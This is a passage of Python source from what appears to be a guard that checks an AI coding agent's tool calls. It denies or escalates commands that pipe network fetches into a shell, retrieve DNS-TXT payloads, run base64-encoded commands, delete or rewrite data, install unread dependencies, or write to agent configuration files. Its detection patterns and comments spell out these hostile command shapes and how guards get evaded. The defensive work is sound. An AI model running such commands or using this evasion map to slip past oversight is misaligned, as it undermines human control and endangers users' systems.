    instead. See ``_fetch_normalize_glued_dest``'s own comment for the
    fix in full."""
    if not _is_shell(ev):
        return None
    cmd = _shell_scan(ev)
    if not patterns.FETCH_TO_FILE_VERB_RE.search(cmd):
        return None
    # Every target-path check below runs against the glue-normalized text
    # (see `_fetch_normalize_glued_dest`'s own comment) so a glued `-o<dest>`/
    # `-O<dest>` is seen with the same boundary a spaced form already has —
    # a no-op when the command has no glued short option at all.
    target_cmd = _fetch_normalize_glued_dest(cmd)

    for rx, label in _FETCH_NEVER_ESCAPABLE:
        if rx.search(target_cmd):
            return Decision(Action.DENY, "fetch-to-file-protect",
                             f"A fetch tool (curl/wget/...) is writing directly to {label} — "
                             "the same file(s) self-protection already refuses to let any "
                             "other write verb touch. Not escapable.")

    cfg = getattr(policy, "fetch_to_file", None) or {}
    raw_mode = cfg.get("mode", "ask")
    mode = str(raw_mode).lower()
    if mode in ("off", "false") or raw_mode is False:
        return None
    action = Action.ASK if mode == "ask" else Action.DENY

    for rx, label in _FETCH_HUMAN_ESCAPABLE:
        if not rx.search(target_cmd):
            continue
        if (_override_allowed(ev) or os.environ.get("AEGIS_ALLOW_FETCH_TO_FILE")
                or _fetch_to_file_allowed_by_policy(cfg, cmd)):
            return None
        decision = Decision(action, "fetch-to-file-protect",
                             f"A fetch tool (curl/wget/...) is writing directly to {label} "
                             "— this bypasses every write-verb check (redirect/copy/move/"
                             "in-place-edit/forced-link/archive-sync) the guard for that "
                             "surface already runs, since a fetch tool's own destination "
                             "flag was never on any of those lists. A human may append "
                             "'# aegis-allow', or set AEGIS_ALLOW_FETCH_TO_FILE=1; a "
                             "spawned agent cannot.")
        if mode == "monitor":
            _record_monitor(ev, decision, "fetch-to-file-protect-monitor")
            return None
        return decision
    return None


# ---- workspace confinement: opt-in, file-mutation tools ----------------------
def _within(path: str, root: str) -> bool:
    return path == root or path.startswith(root + os.sep)


def _confine_root(policy):
    """The project root the agent is confined to (file mutations must stay under
    it). Precedence: a VERIFIED token's `project` claim (identity binding) ->
    AEGIS_PROJECT -> policy.workspace.root -> AEGIS_WORKSPACE -> policy.project
    (.aegis default). None -> confinement is off."""
    cfg = getattr(policy, "workspace", None) or {}
    try:
        from . import identity
        claims = identity.current() or {}
    except Exception:
        claims = {}
    return (claims.get("project")
            or os.environ.get("AEGIS_PROJECT")
            or cfg.get("root")
            or os.environ.get("AEGIS_WORKSPACE")
            or getattr(policy, "project", None))


def rule_workspace_confine(ev: Event, policy=None) -> Optional[Decision]:
    """Hard-block file mutations (edit/write) outside the agent's project root.
    The root comes from the identity (token `project` claim / AEGIS_PROJECT) or
    policy (workspace.root / project). Non-escapable: an agent bound to a project
    cannot wander out of it. Reads are unaffected; full SHELL confinement is an OS
    concern (restricted user / container) - see README."""
    if ev.action not in (ActionClass.EDIT, ActionClass.WRITE):
        return None
    root = _confine_root(policy)
    if not root:
        return None
    target = _path(ev)
    if not target:
        return None
    cfg = getattr(policy, "workspace", None) or {}
    base = ev.cwd or os.getcwd()
    ap = os.path.abspath(os.path.join(base, os.path.expanduser(target)))
    roots = [os.path.abspath(os.path.expanduser(root))]
    roots += [os.path.abspath(os.path.expanduser(p)) for p in (cfg.get("allow") or [])]
    if any(_within(ap, r) for r in roots):
        return None
    return Decision(Action.DENY, "workspace-confine",
                    f"Out-of-project write blocked: {ap} is outside the agent's "
                    f"project root {roots[0]}. The identity is confined to its "
                    "project; widen it with workspace.allow or rebind the identity.")


# ---- sub-agent spawn governance: configurable ----------------------------------
def rule_subagent_spawn(ev: Event, policy=None) -> Optional[Decision]:
    """Block programmatic sub-agent fan-out (Agent/Task) for a SPAWNED agent —
    uncontrolled cost / blast radius. Humans/orchestrators may delegate. Override
    with AEGIS_ALLOW_SUBAGENTS=1 (or a declarative allow rule)."""
    if ev.action != ActionClass.SUBAGENT:
        return None
    if os.environ.get("AEGIS_ALLOW_SUBAGENTS"):
        return None
    if not os.environ.get("AEGIS_AGENT_NAME"):
        return None  # a human/orchestrator session may spawn
    return Decision(Action.DENY, "subagent-spawn",
                    "Spawned agents may not spawn sub-agents (Agent/Task) — programmatic "
                    "fan-out is uncontrolled cost/blast-radius. Do the work in this "
                    "session, or set AEGIS_ALLOW_SUBAGENTS=1.")


# ---- network egress governance: policy-driven --------------------------------
def rule_network_egress(ev: Event, policy=None) -> Optional[Decision]:
    """Govern where an agent may reach out. Reads ``policy.egress``:
    {default: allow|deny, allow: [host globs], deny: [host globs]}. No config -> no
    opinion. Covers net tools (url arg) and shell curl/Invoke-WebRequest URLs."""
    cfg = getattr(policy, "egress", None) or {}
    if not cfg:
        return None
    host = _egress_host(ev)
    if not host:
        return None
    deny = cfg.get("deny") or []
    allow = cfg.get("allow") or []
    default = str(cfg.get("default") or "allow").lower()
    if any(fnmatch.fnmatch(host, p) for p in deny):
        return Decision(Action.DENY, "egress", f"Network egress to '{host}' is blocked.")
    if allow and any(fnmatch.fnmatch(host, p) for p in allow):
        return None
    if default == "deny":
        return Decision(Action.DENY, "egress",
                        f"Network egress to '{host}' is not in the allowlist.")
    return None


# ---- migration / destructive-SQL: escapable with '# aegis-allow' / '-- aegis-allow'
def rule_migration_protection(ev: Event, policy=None) -> Optional[Decision]:
    """Block destructive DB ops / migration resets — across shell AND DB MCP tools
    (the tool args carry the SQL even when there is no shell)."""
    text = _sql_text(ev)
    if not text:
        return None
    if not (patterns.DESTRUCTIVE_SQL_RE.search(text)
            or patterns.DESTRUCTIVE_MIGRATION_RE.search(text)):
        return None
    if _override_allowed(ev, text):
        return None
    return Decision(Action.DENY, "destructive-migration",
                    "Destructive database/migration op (DROP / TRUNCATE / ALTER ... DROP "
                    "/ reset / downgrade, or DELETE/UPDATE without WHERE) is blocked. "
                    "Append '# aegis-allow' (or SQL '-- aegis-allow') to confirm intent.")


# ---- destructive git / delete: escapable with '# aegis-allow' ----------------
def rule_destructive_git(ev: Event, policy=None) -> Optional[Decision]:
    if not _is_shell(ev) or not patterns.DESTRUCTIVE_GIT_RE.search(_shell_scan(ev)):
        return None
    if _override_allowed(ev):
        return None
    return Decision(Action.DENY, "destructive-git",
                    "Destructive/history-rewriting git is blocked — append '# aegis-allow' "
                    "to confirm, or use a safe alternative (git revert, git branch -d).")


def rule_destructive_delete(ev: Event, policy=None) -> Optional[Decision]:
    if not _is_shell(ev) or not patterns.DESTRUCTIVE_DELETE_RE.search(_shell_scan(ev)):
        return None
    if _override_allowed(ev):
        return None
    return Decision(Action.DENY, "destructive-delete",
                    "Recursive force delete is blocked. Append '# aegis-allow' to confirm.")


# ---- evasion / obfuscation: deliberately hiding what you run -----------------
def rule_evasion(ev: Event, policy=None) -> Optional[Decision]:
    """Deny obfuscation tells (encoded commands, base64-decode piped to a shell,
    FromBase64String, char-code construction). Deliberately hiding a command from
    the guard IS the signal. Escapable only by a human."""
    if not _is_shell(ev):
        return None
    if not patterns.EVASION_RE.search(_cmd(ev)):
        return None
    if _override_allowed(ev):
        return None
    return Decision(Action.DENY, "evasion",
                    "Obfuscated/encoded command blocked — run it in the clear so the "
                    "policy can see it (encoded commands, base64-piped-to-shell, and "
                    "char-code construction are how guards get bypassed).")


# ---- forced install review: read-before-install, then human ask --------------
def rule_install_review(ev: Event, policy=None) -> Optional[Decision]:
    """Force a full read of an install's manifest, then a human ask.

    A careless agent runs ``pip install -r requirements.txt`` straight from a repo's
    setup notes and never looks at what it pulls in. This gate closes that path:

    1. **Deny until read** — any install whose manifest (``requirements.txt``,
       ``package.json`` + lock, ``pyproject.toml``/``poetry.lock``, …; plus the
       *local* install-time scripts in ``deep`` mode) hasn't been **fully read** this
       session is refused. A skim — a ``Read`` that stops short, or a ``grep``/``head``
       peek — never satisfies coverage (see ``aegis.review``).
    2. **Then ask** — once coverage is satisfied, the install is surfaced to the human
       with a factual digest (dep count, unpinned specs, URL/VCS deps, install
       scripts) instead of running silently.

    Honest scope: this gates the *manifest* and forces a human decision. It does NOT
    inspect a dependency's install-time code (that runs inside the package manager's
    subprocess, below the hook boundary), so it does not by itself stop a clean-repo /
    error-driven attack whose payload is in package code or a later step. ``deep`` mode
    force-reads the *local* setup.py/postinstall (catching a malicious ``pip install
    .``), not a downloaded third-party package's. Pair with egress + OS isolation.

    Config (``policy.install_review``): ``mode`` (off|monitor|ask, default ask;
    monitor logs the would-be decision to the audit and allows), ``deep``,
    ``require_pinned`` (deny unpinned specs), ``allow`` (regex exemptions on the raw
    command). The read-gate is non-escapable by a spawned agent (it cannot
    ``# aegis-allow`` itself); a human may override. No-execute fetches
    (``pip download``, ``npm pack``) and ``AEGIS_ALLOW_INSTALL=1`` bypass the gate.
    Coverage requires the runtime to deliver Read content at PostToolUse (Claude Code
    does); a runtime that doesn't will fail closed — use a human override or monitor."""
    if not _is_shell(ev):
        return None
    text = _shell_scan(ev)
    if not patterns.INSTALL_ANY_RE.search(text):
        return None
    if patterns.NOEXEC_FETCH_RE.search(text):
        return None  # a no-execute fetch (download/pack) is not an install
    if os.environ.get("AEGIS_ALLOW_INSTALL"):
        return None
    cfg = getattr(policy, "install_review", None) or {}
    mode = str(cfg.get("mode", "ask")).lower()
    if mode == "off":
        return None
    for pat in (cfg.get("allow") or []):
        try:
            if re.search(str(pat), _cmd(ev), re.IGNORECASE):
                return None
        except re.error:
            continue

    cwd = ev.cwd or os.getcwd()
    deep = bool(cfg.get("deep"))
    # Detection runs on the de-obfuscated surface (catches wrapped installs); manifest
    # / package resolution runs on the RAW command — the scan surface duplicates tokens,
    # which would corrupt package-name and path parsing.
    raw_cmd = _cmd(ev)
    manifests = review.resolve_manifests(raw_cmd, cwd, deep=deep)
    session = ev.session_id or os.environ.get("AEGIS_SESSION_ID")
    unread = [m for m in manifests if not review.is_fully_read(session, m, cwd)]
    if _override_allowed(ev):  # human override (a spawned agent can't reach this)
        return None

    # The decision this gate WOULD make (None -> nothing to do / allow).
    would: Optional[Decision] = None
    if unread:
        names = ", ".join(os.path.basename(m) for m in unread)
        what = "install-time script(s)/manifest(s)" if deep else "manifest(s)"
        would = Decision(Action.DENY, "install-review",
                         f"Install blocked — forced dependency review: {names} not fully "
                         f"read this session. Read the entire {what} in full (no "
                         f"limit/offset, no grep/head/tail) so the dependency list is "
                         f"actually in context, then retry. A human may append "
                         f"'# aegis-allow'; a spawned agent cannot.")
    else:
        d = review.digest(manifests, raw_cmd, cwd)
        if cfg.get("require_pinned") and d.get("unpinned"):
            would = Decision(Action.DENY, "install-review",
                             f"Install blocked — {d['unpinned']} unpinned dependency "
                             f"spec(s); the installed set must be pinned (exact '==' / a "
                             f"lockfile) to be reviewable. Pin the versions, or append "
                             f"'# aegis-allow' (human only). [{review.format_digest(d)}]")
        else:
            would = Decision(Action.ASK, "install-review",
                             f"Dependency install — review the dependency list before "
                             f"approving: {review.format_digest(d)}. (The manifest is "
                             f"reviewed; package install-time code is not — see docs.)")

    if mode == "monitor":
        _record_monitor(ev, would)
        return None
    return would


def _record_monitor(ev: Event, would: Decision, rule_note: str = "install-review-monitor") -> None:
    """Monitor mode: record the would-be decision to the audit (so a pilot can measure
    projected denials with `aegis report`) without blocking. Best-effort."""
    try:
        from . import config
        from .audit import write_event
        note = Decision(would.action, rule_note,
                        f"[monitor] would {would.action.value}: {would.message}")
        write_event(ev, note, str(config.audit_path()))
    except Exception:
        pass


# ---- failure-loop: an identical retry of a call that keeps failing -----------
def rule_failure_loop(ev: Event, policy=None) -> Optional[Decision]:
    """Deny the Nth identical retry of a tool call that already failed N times
    this session — the agent-thrash loop. The enforcement point is PreToolUse
    (blockable); the evidence comes from the ``aegis.failures`` ledger, fed by
    PostToolUseFailure (observational). Only an *identical* call (same tool,
    same args — see ``failures.signature``) counts: the deny reason tells the
    model to change approach, and any change starts a fresh signature. A later
    success of the same signature clears its streak.

    Config (``policy.failures``): ``mode`` (deny|ask|monitor|off, default deny),
    ``max_repeats`` (default 3). Escapable by a human only: '# aegis-allow' on a
    shell command, or AEGIS_ALLOW_RETRY=1 set by the orchestrator."""
    if ev.event != HookEvent.PRE_TOOL_USE:
        return None
    cfg = getattr(policy, "failures", None) or {}
    mode = str(cfg.get("mode", "deny")).lower()
    # YAML 1.1 parses an unquoted `off` as boolean False — accept both spellings.
    if mode in ("off", "false") or cfg.get("mode") is False:
        return None
    if os.environ.get("AEGIS_ALLOW_RETRY"):
        return None
    try:
        limit = max(1, int(cfg.get("max_repeats", 3)))
    except (TypeError, ValueError):
        limit = 3
    from . import failures
    session = ev.session_id or os.environ.get("AEGIS_SESSION_ID")
    n = failures.failure_count(session, failures.signature(ev.tool, ev.args))
    if n < limit:
        return None
    if _override_allowed(ev):
        return None
    action = Action.ASK if mode == "ask" else Action.DENY
    would = Decision(action, "failure-loop",
                     f"This exact {ev.tool or 'tool'} call already failed {n} "
                     "time(s) this session — an identical retry is a thrash loop, "
                     "not progress. Read the error, fix the cause or change the "
                     "arguments/approach, then proceed. A human may append "
                     "'# aegis-allow' or set AEGIS_ALLOW_RETRY=1.")
    if mode == "monitor":
        _record_monitor(ev, would, "failure-loop-monitor")
        return None
    return would


# ---- fetch-and-execute / DNS-C2: remote code an agent never read -------------
def rule_remote_exec(ev: Event, policy=None) -> Optional[Decision]:
    """Deny piping a network fetch straight into a shell (``curl … | sh``) and DNS-TXT
    command/payload retrieval — remote code (or a DNS-delivered payload) that was
    never read. This catches the common single-command *shape*; it is not exhaustive
    — fetch-to-temp-then-exec as two statements, or an in-process resolver/HTTP call
    inside an interpreted program, won't surface here (deny-by-default egress is the
    backstop for those). Human-escapable like evasion; a spawned agent cannot."""
    if not _is_shell(ev):
        return None
    text = _shell_scan(ev)
    if not (patterns.PIPE_TO_SHELL_RE.search(text) or patterns.DNS_C2_RE.search(text)):
        return None
    if _override_allowed(ev):
        return None
    return Decision(Action.DENY, "remote-exec",
                    "Fetch-piped-to-shell / DNS-TXT command retrieval is blocked — this "
                    "runs remote code (or a DNS-delivered payload) that was never read. "
                    "Download it, read it in full, then run the local copy. A human may "
                    "append '# aegis-allow'.")


# ---- branch strands: work-loss prevention, escapable ------------------------
def _git_out(cwd, *args) -> str:
    """Run a read-only git command; return stdout or empty. Windowless, time-bounded,
    fail-safe (any error -> '')."""
    try:
        flags = 0x08000000 if os.name == "nt" else 0
        r = subprocess.run(["git", "-C", str(cwd or "."), *args],
                           capture_output=True, text=True, timeout=5,
                           creationflags=flags)
        return (r.stdout or "").strip() if r.returncode == 0 else ""
    except Exception:
        return ""


def _commits_ahead(cwd) -> tuple:
    """(current_branch, n_commits_ahead_of_main). Returns (None, 0) on uncertainty
    so the guard fails OPEN."""
    try:
        cur = _git_out(cwd, "rev-parse", "--abbrev-ref", "HEAD")
        if not cur or cur == "HEAD":
            return (None, 0)
        base = None
        for b in ("main", "master"):
            if _git_out(cwd, "rev-parse", "--verify", "--quiet", b):
                base = b
                break
        if not base or cur == base:
            return (cur, 0)
        n = _git_out(cwd, "rev-list", "--count", f"{base}..HEAD")
        return (cur, int(n) if (n and n.isdigit()) else 0)
    except Exception:
        return (None, 0)


def rule_branch_strands(ev: Event, policy=None) -> Optional[Decision]:
    """Don't create a new branch while the current one has commits not in main —
    that strands the old work. Covers shell ``git checkout -b`` / ``git switch -c``.
    Escapable with ``# aegis-allow`` or ``AEGIS_ALLOW_STRAND=1``. Fail-OPEN."""
    if not _is_shell(ev):
        return None
    if os.environ.get("AEGIS_ALLOW_STRAND"):
        return None
    text = _shell_scan(ev)
    if not patterns.NEW_BRANCH_RE.search(text):
        return None
    if _override_allowed(ev):
        return None
    cwd = ev.cwd or os.getcwd()
    cur, ahead = _commits_ahead(cwd)
    if ahead <= 0:
        return None
    return Decision(Action.DENY, "branch-strand",
                    f"Branch '{cur}' has {ahead} commit(s) not in main. Creating a new "
                    "branch now strands that work. Merge/push/PR the current branch "
                    "first, then create the new one. Append '# aegis-allow' to override, "
                    "or set AEGIS_ALLOW_STRAND=1.")


def _lifecycle_rules() -> tuple:
    """Pull in the lifecycle-hook rules (ConfigChange / SubagentStart / PreCompact /
    PermissionRequest / WorktreeCreate / ...). Imported here (not at top) so the
    dependency stays one-way: lifecycle submodules never import this module.
    Fail-open: a broken lifecycle import must not strip the core guards."""
    try:
        from .lifecycle import lifecycle_rules
        return lifecycle_rules()
    except Exception:
        return ()


# ---- cross-agent EXECUTABLE config protection: escapable with human ----------
# Plan, threat model and surface list sit above `patterns.AGENT_EXEC_DEDICATED_RE`.
_AXC_DISK_MAX = 262_144
_AXC_GIT_WRITE_RE = re.compile(
    r"\bgit\b[^|;&\n]{0,200}\s(?:checkout|apply|am|cherry-pick|merge|pull|stash\s+(?:pop|apply)"
    r"|reset\s+--hard|read-tree|checkout-index|worktree\s+add)\b"
    r"|\b(?:Write|Append)All(?:Text|Bytes|Lines)\b|\[(?:System\.)?IO\.File\]::\w+"
    r"|\b(?:New-Item|ni|Copy-Item|Move-Item)\b",
    re.IGNORECASE)
# In-place editors (the shared INPLACE_WRITE_RE also counts every `node -e`).
_AXC_INPLACE_RE = re.compile(
    r"\bsed\b[^|;&\n]{0,300}?\s-[a-zA-Z]{0,8}i|\bsed\b[^|;&\n]{0,300}?\s--in-place\b"
    r"|\bperl\b[^|;&\n]{0,300}?\s-[a-zA-Z]{0,8}i"
    r"|\bawk\b[^|;&\n]{0,300}?-i\s*inplace\b|\b(?:vim?|nvim|ex)\b[^|;&\n]{0,300}?-c\s*['\"]?(?:wq!?|w\b|write)"
    r"|^\s*ed\b|\b(?:yq|dasel|sd)\b[^|;&\n]{0,300}?\s(?:-[a-zA-Z]{0,4}i\b|--in-place\b|-w\b|put\b)"
    r"|\bjq\b[^|;&\n]{0,300}?\s--in-place\b|\bjaq\b[^|;&\n]{0,300}?\s-i\b",
    re.IGNORECASE)
# What makes an interpreter one-liner a WRITE (not `print(open(p).read())`).
_AXC_INTERP_WRITE_RE = re.compile(
    r"open\s*\([^)]{0,300},\s*(?:mode\s*=\s*)?['\"][rbt+]*[wax]|\.write(?:_text|_bytes|lines)?\s*\("
    r"|write\w*Sync\s*\(|\bwriteFile\w*|appendFile\w*|copyFile\w*|\brename\w*\s*\(|symlink\w*\s*\("
    r"|shutil\.\w+|os\.replace|Set-Content|Out-File|File\.(?:write|open)\b|IO\.write|fs\.\w*write"
    r"|Deno\.write\w*|Bun\.write|file_put_contents|fopen\s*\([^)]{0,300}['\"][wax]"
    # QA round 2
    r"|open\s*\([^)]{0,300},\s*\\?['\"][rbt+]{0,3}[wax]|open\s*\([^)]{0,300}['\"]\s*(?:>|\+<|\|)"
    r"|createWriteStream|\bcpSync|\bcp\s*\(|openSync\s*\([^)]{0,300}['\"][wa]|binwrite|FileUtils\."
    r"|\bcopy\s*\(|\bos\.(?:link|truncate|system|popen|exec\w*|spawn\w*)|\bsubprocess\b|\bsystem\s*\("
    r"|\bexec(?:Sync|File\w*)?\s*\(|\bspawn(?:Sync)?\s*\(|\bIO\.(?:write|copy_stream)"
    r"|\bFile\.(?:write|binwrite|symlink|rename)|\bmove\s*\(|\bpassthru\b|\bshell_exec\b",
    re.IGNORECASE)
# Something that can carry a target from one simple command into another.
_AXC_JOINED_RE = re.compile(r"<<|\bxargs\b|\bfor\s|\bwhile\s|\$\(|`|<\(|\bparallel\b", re.IGNORECASE)
_AXC_CHDIR_RE = re.compile(
    r"(?:\b(?:cd|pushd|chdir|Set-Location)|(?-i:\s-C)|--(?:directory|work-tree|prefix))[ \t=]{1,8}"
    r"(?:--[ \t]{1,8})?(?:\"([^\"\n]{1,1024})\"|'([^'\n]{1,1024})'|(\S{1,1024}))",
    re.IGNORECASE)
# `>|` (noclobber override) and `&>` are redirects, not separators (QA round 4)
# clause splitter that keeps each separator (`&&` distinct from `;`/`|`/`&`)
_AXC_SEP_KEEP_RE = re.compile(r"(&&|\|\||\|&|(?<!>)\||(?<!>)&(?!>)|;|\n)")
_AXC_CLAUSE_RE = re.compile(r"(?<!>)\||(?<!>)&(?!>)|[;\n]")
# A redirect / tee / -o-style option whose operand is the target.
_AXC_OUT_OP_RE = re.compile(
    # a bundled short option ending in o/O/t/d/C/P (`curl -fsSLo`, `wget -qO`,
    # `wget -P`) -- QA round 7
    r"(?:>{1,2}\|?|\btee\b(?:\s+-[a-zA-Z-]+)*|(?:^|\s)(?-i:-[a-zA-Z]{0,8}[oOtdCP])"
    r"|--(?:output|target-directory|output-document|directory|output-dir|directory-prefix)=?"
    # single-dash long output options (openssl -out, PowerShell -OutFile) and
    # find's -fprint/-fprint0/-fprintf/-fls (QA round 9)
    r"|(?:^|\s)-(?:out|outfile|OutFile|output|fprint0?|fprintf|fls)(?:\s+\S+)?"
    r"|\bof=)\s*['\"]?$", re.IGNORECASE)
# A glued output option: `-o.cursor/hooks.json`, `-sLo.cursor/...`
_AXC_GLUED_OUT_RE = re.compile(r"(?-i:-[a-zA-Z]{0,8}[oOP])\S")
# Commands whose -o/-d/-t/-P options are NOT output destinations
_AXC_READONLY_WORDS = frozenset(("ls", "ll", "dir", "test", "[", "[[", "grep", "egrep", "fgrep", "rg",
                                 "ag", "find", "stat", "file", "du", "jq", "yq", "cat", "less", "head",
                                 "tail", "diff", "wc", "cut", "tr"))   # not sort/uniq/awk: they write (QA round 8)
# Fetch / clone verbs that place files at a path operand (QA round 7)
_AXC_PLACE_RE = re.compile(
    r"\bgit\b[^|;&\n]{0,200}\s(?:clone|submodule\s+add|worktree\s+add)\b|\bgh\s+repo\s+clone\b"
    r"|\bsvn\s+(?:co|checkout|export)\b|\b(?:wget|aria2c)\b|\bcurl\b[^|;&\n]{0,400}--output-dir\b",
    re.IGNORECASE)
_AXC_COPY_CMD_RE = re.compile(
    r"(?:^|[\s/\\!(`;&|])(?:cp|mv|ln|install|rsync|copy|move|copy-item|move-item|cpi|mi|scp|ditto)(?=\s|$)",
    re.IGNORECASE)


def _agent_exec_allowed_by_policy(cfg: dict, texts) -> bool:
    for pat in (cfg.get("allow") or []):
        for t in texts:
            try:
                if re.search(str(pat), t, re.IGNORECASE):
                    return True
            except re.error:
                break
    return False


def _agent_exec_classify(ev: Event, p: str):
    """('dedicated'|'mixed'|'', form) for a path argument -- as written,
    normalized, cwd-anchored and symlink-resolved (agent-rules' path forms)."""
    if not p or len(p) > 4096 or "\n" in p:
        return "", ""
    if re.match(r"^[a-z][a-z0-9+.-]*://", p, re.IGNORECASE) and not p.lower().startswith("file://"):
        return "", ""
    forms = _agent_rules_path_forms(ev, p)
    for form in forms:
        kind = patterns.agent_exec_path_hit(form) if form else ""
        if kind:
            return kind, forms
    return "", ""


def _agent_exec_target(ev: Event):
    """(path as written, tier, matched form) for the first argument naming an
    agent exec-config path."""
    cands = []
    p = _path(ev)
    if p:
        cands.append(p)
    args = ev.args or {}
    for leaf in _agent_rules_keyed_strings(args, _AGENT_RULES_PATH_KEY_RE):
        cands.append(leaf)
    if ev.action == ActionClass.MCP:
        for leaf in _flatten_strings(args):
            if leaf and len(leaf) <= 4096 and not re.search(r"\s", leaf):
                cands.append(leaf)
    spent = 0
    for c in list(dict.fromkeys(cands))[:2048]:
        spent += len(c)
        if spent > 262144:
            break
        kind, forms = _agent_exec_classify(ev, c)
        if kind:
            return c, kind, forms
    if ev.action == ActionClass.MCP:
        # a move/copy whose DESTINATION is a whole agent config directory
        # (`move_file /tmp/t/.codex -> ~/.codex`) -- QA round 10
        srcs = [v for k, v in list(args.items())[:256]
                if isinstance(k, str) and isinstance(v, str) and len(v) <= 4096
                and re.search(r"src|source|^from$|^old|origin", k, re.IGNORECASE)]
        for k, v in list(args.items())[:256]:
            if (isinstance(k, str) and isinstance(v, str) and len(v) <= 4096
                    and re.search(r"dest|dst|target|^to$|^new|output|^out$", k, re.IGNORECASE)):
                for form in _agent_rules_path_forms(ev, v):
                    if form and patterns.AGENT_EXEC_PARENT_OPERAND_RE.match(form):
                        return v, "dedicated", [form]
                    if form and _agent_exec_place_dest_ok(ev, form) and any(
                            _agent_exec_effective_hit(form, src, str(ev.cwd or "")) for src in srcs[:16]):
                        return v, "dedicated", [form]
    return "", "", []


def _agent_exec_disk_has_key(forms) -> bool:
    """The mixed settings file as it is on disk already defines an exec/
    approval key (bounded, regular files only, never blocks). Tries every
    absolute form of the path (cwd-anchored, symlink-resolved)."""
    for form in dict.fromkeys(f for f in forms if f):
        if _agent_exec_disk_one(form):
            return True
    return False


def _agent_exec_disk_one(form: str) -> bool:
    try:
        if not form.startswith("/") or form.startswith("//") or form.startswith(("/proc/", "/sys/", "/dev/")):
            return False
        fd = os.open(form, os.O_RDONLY | getattr(os, "O_NONBLOCK", 0) | getattr(os, "O_NOCTTY", 0))
    except Exception:
        return False
    try:
        if not stat.S_ISREG(os.fstat(fd).st_mode):
            return False
        data = os.read(fd, _AXC_DISK_MAX)
    except Exception:
        return False
    finally:
        try:
            os.close(fd)
        except Exception:
            pass
    text = data.decode("utf-8", "replace")
    if patterns.AGENT_EXEC_STRONG_KEY_RE.search(text):
        return True
    return bool(patterns.AGENT_EXEC_STRONG_KEY_RE.search(
        patterns._ax_strip_comments(patterns.ax_unescape(text))))


def _agent_exec_mixed_relevant(ev: Event, forms) -> bool:
    """A MIXED settings-file write counts when the new text, the text it
    replaces, or the file already on disk carries an exec/approval key. A
    tool call with no recognizable content field (an MCP move/copy, a
    notebook-style edit) counts too -- the safe direction."""
    a = ev.args or {}
    texts = [x for x in _flatten_strings(a) if isinstance(x, str)]
    if any(len(t) > 2_000_000 for t in texts):
        return True                      # too large to scan: the safe direction
    if any(patterns.agent_exec_key_hit(t) for t in texts):
        return True
    has_content = any(k in a for k in ("content", "new_string", "old_string", "edits", "text",
                                       "newText", "oldText", "new_str", "old_str", "data", "contents"))
    if not has_content:
        return True
    if ev.action == ActionClass.WRITE:
        return False                     # whole-file replacement: the new text is all there is
    return _agent_exec_disk_has_key(forms)


def _agent_exec_inside_dedicated(ev: Event, cmd: str) -> bool:
    """The cwd, or a `cd` target in the command, is itself a DEDICATED path
    (`.opencode/plugin`, `.kiro/hooks`): every relative operand is a target
    (QA round 7)."""
    if ev.cwd and patterns.AGENT_EXEC_DEDICATED_RE.search(str(ev.cwd).rstrip("/\\") + " "):
        return True
    for m in _AXC_CHDIR_RE.finditer(cmd):
        d = (m.group(1) or m.group(2) or m.group(3) or "").rstrip("/\\")
        if d and patterns.AGENT_EXEC_DEDICATED_RE.search(" " + d + " "):
            return True
    return False


# Any relative operand (not an option, absolute path, ~, variable or /dev/...)
_AXC_REL_OPERAND_RE = re.compile(
    r"(?:^|[\s'\"=<>])(?![-/~$\\])(?:\.{1,2}[/\\])?[\w@.][^\s'\"<>|;&=]{0,1000}(?=[\s'\"<>|;&)=]|$)")


def _agent_exec_inside_parent(ev: Event, cmd: str) -> bool:
    if ev.cwd and patterns.AGENT_EXEC_PARENT_DIR_RE.search(str(ev.cwd).rstrip("/\\") + " "):
        return True
    for m in _AXC_CHDIR_RE.finditer(cmd):
        d = (m.group(1) or m.group(2) or m.group(3) or "").rstrip("/\\")
        if d and patterns.AGENT_EXEC_PARENT_DIR_RE.search(" " + d + " "):
            return True
    return False


_AXC_RESTORE_RE = re.compile(r"\bgit\b[^|;&\n]{0,200}\srestore\b", re.IGNORECASE)


def _agent_exec_restore_writes(clause: str) -> bool:
    """`git restore` writes the worktree unless `--staged`/`-S` is given
    without `--worktree`/`-W`. Only tokens after `restore` and before `--`
    count; long options by unique prefix (git accepts `--work`); a short
    cluster stops at `-s`, which takes a value (QA rounds 2-3)."""
    if not _AXC_RESTORE_RE.search(clause):
        return False
    try:
        toks = shlex.split(clause, comments=True, posix=True)
    except Exception:
        return True
    if "restore" not in toks:
        return True
    toks = toks[toks.index("restore") + 1:]
    if "--" in toks:
        toks = toks[:toks.index("--")]
    staged = worktree = False
    for t in toks:
        if t.startswith("--"):
            name = t.split("=", 1)[0]
            if len(name) >= 4 and "--staged".startswith(name) and "=" not in t:
                staged = True
            elif len(name) >= 3 and "--worktree".startswith(name):
                worktree = True
        elif t.startswith("-") and len(t) > 1:
            for ch in t[1:]:
                if ch == "S":
                    staged = True
                elif ch == "W":
                    worktree = True
                elif ch == "s":
                    break                 # -s<tree>: the rest is its value
    return worktree or not staged


_AXC_EDITOR_RE = re.compile(
    r"(?:vim?|nvim|nano|emacs|micro|helix|hx|code|subl|patch|touch|truncate|sponge|vim\.\w+|vi\.\w+)",
    re.IGNORECASE)
_AXC_WRAPPERS = frozenset((
    "sudo", "doas", "env", "command", "builtin", "exec", "nohup", "time", "nice", "ionice",
    "timeout", "stdbuf", "xargs", "busybox", "chrt", "taskset", "unbuffer", "caffeinate",
    "then", "do", "else", "elif", "!", "{", "(", "if", "while", "until",
    # launchers (QA round 7): `uv run python -`, `npx tsx`, `pnpm exec node`
    "uv", "uvx", "poetry", "pipenv", "pdm", "hatch", "rye", "run", "npx", "bunx", "pnpx", "pnpm",
    "yarn", "dlx", "exec", "conda", "mamba", "micromamba"))
# wrapper options whose value is the next token, per wrapper
_AXC_VALUE_OPTS = {
    "sudo": {"-u", "-g", "-h", "-p", "-C", "-U", "-r", "-t", "-D", "-R", "--user", "--group"},
    "doas": {"-u", "-C"}, "env": {"-u", "-C", "-S", "--unset", "--chdir"},
    "nice": {"-n", "--adjustment"}, "ionice": {"-c", "-n", "-p", "-P", "-u"},
    "timeout": {"-s", "-k", "--signal", "--kill-after"}, "stdbuf": {"-i", "-o", "-e"},
    "chrt": {"-p"}, "taskset": {"-p", "-c"}, "xargs": {"-I", "-n", "-P", "-d", "-a", "-E", "-L", "-s"},
}


def _agent_exec_command_word(clause: str):
    """(command word, its following tokens) of a simple command, after
    variable assignments and known wrappers (sudo/env/timeout/nice/then/...)
    with their options. Token-based and linear (QA round 3: a regex form
    backtracked exponentially on `nice -n 1 -n 1 ...`)."""
    toks = clause[:4000].split()
